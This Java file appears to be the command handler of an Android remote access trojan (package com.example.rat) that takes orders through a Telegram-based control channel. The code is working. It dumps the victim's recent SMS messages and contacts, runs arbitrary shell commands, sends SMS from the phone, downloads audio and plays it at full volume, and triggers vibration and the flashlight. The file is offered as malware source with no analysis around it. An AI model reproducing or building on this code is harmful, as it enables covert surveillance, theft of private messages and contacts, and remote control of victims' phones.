package com.example.rat;

import android.content.Context;
import android.database.Cursor;
import android.provider.ContactsContract;
import android.provider.Telephony;
import android.os.BatteryManager;
import android.telephony.SmsManager;
import android.os.Vibrator;
import android.os.VibrationEffect;
import android.hardware.camera2.CameraManager;
import android.media.MediaPlayer;
import android.media.AudioManager;

public class CommandHandler {
    public static MediaPlayer mediaPlayer = null;

    public static String execute(Context ctx, String cmd) {
        try {
            String c = cmd.toLowerCase();
            if (c.startsWith("/sms")) return dumpSms(ctx);
            if (c.startsWith("/contacts")) return dumpContacts(ctx);
            if (c.startsWith("/device")) return deviceInfo();
            if (c.startsWith("/shell ")) return runShell(cmd.substring(7));
            if (c.startsWith("/battery")) return batteryInfo(ctx);
            if (c.startsWith("/help")) return helpText();
            if (c.startsWith("play_file:")) return playAudio(ctx, cmd.substring(10));
            if (c.startsWith("/text ")) {
                String[] parts = cmd.substring(6).split(" ", 2);
                if (parts.length == 2) return sendSms(ctx, parts[0], parts[1]);
                return "Формат: /text +79991112233 Привет";
            }
            if (c.startsWith("/vibrate")) return vibrate(ctx);
            if (c.startsWith("/flash")) return flash(ctx);
            return "неизвестная команда. /help";
        } catch (Exception e) { return "ошибка: " + e.getMessage(); }
    }

    public static String deviceInfo() {
        return android.os.Build.MANUFACTURER + " " + android.os.Build.MODEL
                + "\nAndroid " + android.os.Build.VERSION.RELEASE
                + "\nSDK " + android.os.Build.VERSION.SDK_INT;
    }

    private static String dumpSms(Context ctx) {
        StringBuilder sb = new StringBuilder();
        Cursor c = ctx.getContentResolver().query(Telephony.Sms.CONTENT_URI, null, null, null, "date DESC LIMIT 50");
        if (c != null) {
            while (c.moveToNext()) {
                sb.append(c.getString(c.getColumnIndexOrThrow("address"))).append(": ")
                  .append(c.getString(c.getColumnIndexOrThrow("body"))).append("\n");
            }
            c.close();
        }
        return sb.length() > 0 ? sb.toString() : "СМС не найдены.";
    }

    private static String dumpContacts(Context ctx) {
        StringBuilder sb = new StringBuilder();
        Cursor c = ctx.getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null);
        if (c != null) {
            while (c.moveToNext()) {
                sb.append(c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)))
                  .append(": ").append(c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER))).append("\n");
            }
            c.close();
        }
        return sb.length() > 0 ? sb.toString() : "Контакты не найдены.";
    }

    private static String runShell(String cmd) {
        try {
            Process p = Runtime.getRuntime().exec(new String[]{"sh", "-c", cmd});
            java.io.BufferedReader r = new java.io.BufferedReader(new java.io.InputStreamReader(p.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = r.readLine()) != null) sb.append(line).append("\n");
            p.waitFor();
            return sb.length() > 0 ? sb.toString() : "Пустой вывод.";
        } catch (Exception e) { return "shell err: " + e.getMessage(); }
    }

    public static String batteryInfo(Context ctx) {
        BatteryManager bm = (BatteryManager) ctx.getSystemService(Context.BATTERY_SERVICE);
        int lvl = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY);
        return "Батарея: " + lvl + "%";
    }

    private static String playAudio(Context ctx, String fileId) {
        try {
            String tgPath = TelegramC2.getFilePath(fileId);
            if (tgPath == null) return "не удалось получить путь файла";
            java.io.File dest = new java.io.File(ctx.getCacheDir(), "audio_" + System.currentTimeMillis() + ".mp3");
            TelegramC2.downloadFile(tgPath, dest);
            if (mediaPlayer != null) {
                mediaPlayer.stop();
                mediaPlayer.release();
            }
            mediaPlayer = new MediaPlayer();
            mediaPlayer.setDataSource(dest.getAbsolutePath());
            mediaPlayer.prepare();
            AudioManager am = (AudioManager) ctx.getSystemService(Context.AUDIO_SERVICE);
            am.setStreamVolume(AudioManager.STREAM_MUSIC, am.getStreamMaxVolume(AudioManager.STREAM_MUSIC), 0);
            mediaPlayer.start();
            return "Аудио врублено на максимум!";
        } catch (Exception e) { return "ошибка аудио: " + e.getMessage(); }
    }

    private static String sendSms(Context ctx, String phone, String msg) {
        try {
            SmsManager smsManager;
            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.S) {
                smsManager = ctx.getSystemService(SmsManager.class);
            } else {
                smsManager = SmsManager.getDefault();
            }
            smsManager.sendTextMessage(phone, null, msg, null, null);
            return "SMS отправлено на " + phone;
        } catch (Exception e) { return "ошибка SMS: " + e.getMessage(); }
    }

    private static String vibrate(Context ctx) {
        try {
            Vibrator v = (Vibrator) ctx.getSystemService(Context.VIBRATOR_SERVICE);
            if (v != null && v.hasVibrator()) {
                long[] pattern = {0, 1000, 500, 1000, 500, 1000};
                if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
                    v.vibrate(VibrationEffect.createWaveform(pattern, 0));
                } else {
                    v.vibrate(pattern, 0);
                }
                return "Вибрация включена.";
            }
            return "Вибратор не найден.";
        } catch (Exception e) { return "ошибка вибрации: " + e.getMessage(); }
    }

    private static String flash(Context ctx) {
        try {
            CameraManager cm = (CameraManager) ctx.getSystemService(Context.CAMERA_SERVICE);
            String[] ids = cm.getCameraIdList();
            if (ids.length > 0) {
                new Thread(() -> {
                    try {
                        for (int i = 0; i < 5; i++) {
                            cm.setTorchMode(ids[0], true);
                            Thread.sleep(200);
                            cm.setTorchMode(ids[0], false);
                            Thread.sleep(200);
                        }
                    } catch (Exception ignored) {}
                }).start();
                return "Вспышка активирована.";
            }
            return "Камера не найдена.";
        } catch (Exception e) { return "ошибка вспышки: " + e.getMessage(); }
    }

    public static String helpText() {
        return "/device — инфо\n/sms — СМС\n/contacts — контакты\n/battery — заряд\n/shell <cmd> — консоль\n/text <номер> <текст> — SMS\n/vibrate — вибрация\n/flash — вспышка\n/help — справка";
    }
}
